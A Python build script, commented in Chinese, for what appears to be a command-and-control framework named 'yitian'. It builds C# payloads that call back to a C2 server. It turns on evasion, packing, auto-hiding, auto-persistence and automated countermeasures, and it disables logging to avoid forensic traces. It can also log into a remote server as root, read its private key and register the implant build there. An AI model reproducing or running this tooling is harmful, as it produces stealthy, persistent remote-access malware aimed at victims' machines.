# -*- coding: utf-8 -*-
"""构建 C# 载荷到指定输出名，返回 build_id / sha / 大小。

两种用法：

1) 本机构建（默认）——载荷连本机服务端
       python tools\\build_cs.py yjfinal

2) 跨机构建——载荷连远端服务端
       python tools\\build_cs.py yjremote remote=<SSH_HOST>:<SSH_PORT> \\
              remote_pwd=<SSH_PWD> host=<C2_HOST> port=18443

   注意 remote= 的端口是 **SSH 端口**（部署通道），host=/port= 才是载荷回连的
   C2 端口。两者完全不同，别混。远端对外 C2 端口见 deploy_srv.py 的 TCP_PORT。

为什么必须区分：载荷里内嵌的是**服务端公钥**（Cfg.ServerPubB64），
它必须与真正要连的那台服务器的私钥配对。用本地公钥构建、host 指向远端，
握手必然失败 —— 这是密码学约束，不是配置疏漏。

跨机构建为什么不能直接在远端做：远端是 Linux，没有 csc.exe。
所以流程是「本地编译 + 远端公钥 + 远端登记」：
   a. SSH 读远端 /root/.yitian/server.key，算出公钥
   b. 把公钥作为 server_pub_b64 传给本地 cs_builder
   c. 编译完成后拿 build_id/build_token 调远端 API 登记
远端 psk_of() 只有登记过才能推 PSK，漏了这一步照样连不上。
"""
import base64
import hashlib
import json
import os
import sys
import urllib.request

HOME = os.path.expanduser("~")
with open(os.path.join(HOME, ".yitian", "server.json"), "r", encoding="utf-8") as fh:
    CFG = json.load(fh)

# 先扫一遍参数，server= / token= / remote= 要在建立 BASE 之前生效
_argv = sys.argv[2:]
_override = {}
for _a in _argv:
    if "=" in _a:
        _k, _v = _a.split("=", 1)
        _override[_k] = _v

TOKEN = _override.pop("token", None) or CFG["api_token"]
BASE = _override.pop("server", None) or "http://127.0.0.1:5000"
REMOTE = _override.pop("remote", None)          # "host:port" 形式的 SSH 端点
REMOTE_PWD = _override.pop("remote_pwd", None)
REMOTE_USER = _override.pop("remote_user", "root")


def api(path, body=None, timeout=180):
    data = None
    if body is not None:
        data = json.dumps(body).encode("utf-8")
    req = urllib.request.Request(BASE + path, data=data)
    req.add_header("Authorization", "Bearer " + TOKEN)
    req.add_header("Content-Type", "application/json")
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return json.loads(r.read().decode("utf-8"))


name = sys.argv[1] if len(sys.argv) > 1 else "yj_adv6"
kw = {}
for a in sys.argv[2:]:
    if "=" in a:
        k, v = a.split("=", 1)
        if k in ("server", "token", "remote", "remote_pwd", "remote_user"):
            continue          # 已在上面消费，不能混进构建参数
        if v.lower() in ("true", "false"):
            kw[k] = v.lower() == "true"
        elif v.isdigit():
            kw[k] = int(v)
        else:
            kw[k] = v

body = {
    "lang": "cs",
    "name": name,
    "transport": "tcp",
    "mode": "session",
    "host": "127.0.0.1",
    "port": 18443,
    "exe": True,
    "sourceless": True,
    "evasion": True,
    "console": False,
    # 全自动：加壳 + 自动隐藏 + 自动持久化 + 上线即自动对抗
    "pack": True,
    "autohide": True,
    "autopersist": True,
    "persist_method": "auto",
    "auto_ops": True,
    "auto_ops_level": "full",
    # debug 默认关：yj_cs.log 会明文记录整条对抗链的动作，本身就是取证线索。
    # 只有排查问题时才手动传 debug=true。
    "debug": False,
}
body.update(kw)

# ---------------------------------------------------------------- 跨机构建 --
_ssh = None
if REMOTE:
    try:
        import paramiko
    except ImportError:
        raise SystemExit("跨机构建需要 paramiko：pip install paramiko")
    rhost, _, rport = REMOTE.partition(":")
    rport = int(rport or 22)
    if not REMOTE_PWD:
        raise SystemExit("跨机构建需要 remote_pwd=<SSH 密码>")
    _ssh = paramiko.SSHClient()
    _ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    _ssh.connect(rhost, port=rport, username=REMOTE_USER, password=REMOTE_PWD,
                 timeout=30, allow_agent=False, look_for_keys=False)
    print("[remote] 已登录 %s@%s:%d" % (REMOTE_USER, rhost, rport))

    # 读远端私钥 → 算公钥。私钥只在本进程内存里用一次，不落盘。
    _si, _so, _se = _ssh.exec_command(
        "cat /root/.yitian/server.key | base64 -w0", timeout=30)
    _raw = base64.b64decode(_so.read().decode().strip())
    _err = _se.read().decode().strip()
    if len(_raw) != 32:
        raise SystemExit("远端 server.key 读取失败（%d 字节）%s" % (len(_raw), _err))
    sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
    from yitian.common.purecrypto import x25519_base
    _pub = x25519_base(_raw)
    body["server_pub_b64"] = base64.b64encode(_pub).decode()
    print("[remote] 远端公钥: %s" % _pub.hex()[:32])

r = api("/api/builds", body)
path = r.get("path")
print("build:", json.dumps({k: v for k, v in r.items() if k not in ("path", "log")},
                           ensure_ascii=False))
print("path :", path)
if path and os.path.exists(path):
    h = hashlib.sha256(open(path, "rb").read()).hexdigest()
    print("size :", os.path.getsize(path))
    print("sha  :", h[:16])

# ------------------------------------------------------- 把 build 登记到远端 --
if _ssh is not None:
    bid = r.get("build_id")
    btok = r.get("build_token")
    if not bid or not btok:
        raise SystemExit("服务端未返回 build_id/build_token，无法在远端登记")
    # 远端登记靠写它自己的 SQLite。用远端 Python 直接调 store，
    # 避免为了一个内部动作再暴露一个 API 端点。
    py = (
        "import json,sys;"
        "sys.path.insert(0,'/opt/yitian');"
        "from yitian.common.config import Config;"
        "from yitian.server.store import Store;"
        "c=Config().load();s=Store(c.db_path);"
        "s.add_build(%r,'%s','tcp','session',json.loads(%r));"
        "print('registered')"
    ) % (bid, name, json.dumps({"name": name, "transport": "tcp", "mode": "session",
                                "host": body.get("host"), "port": body.get("port"),
                                "build_token": btok, "lang": "cs"}))
    _si, _so, _se = _ssh.exec_command("python3 -c %s" % json.dumps(py), timeout=60)
    out = _so.read().decode().strip()
    err = _se.read().decode().strip()
    print("[remote] 登记结果:", out or err)
    if "registered" not in out:
        print("[remote] !! 登记失败，载荷上线会握手失败：", err[:400])
    # 重启远端服务端，让它重新加载 builds 表
    _ssh.exec_command("systemctl restart yitian", timeout=60)[1].read()
    print("[remote] yitian.service 已重启")
    _ssh.close()
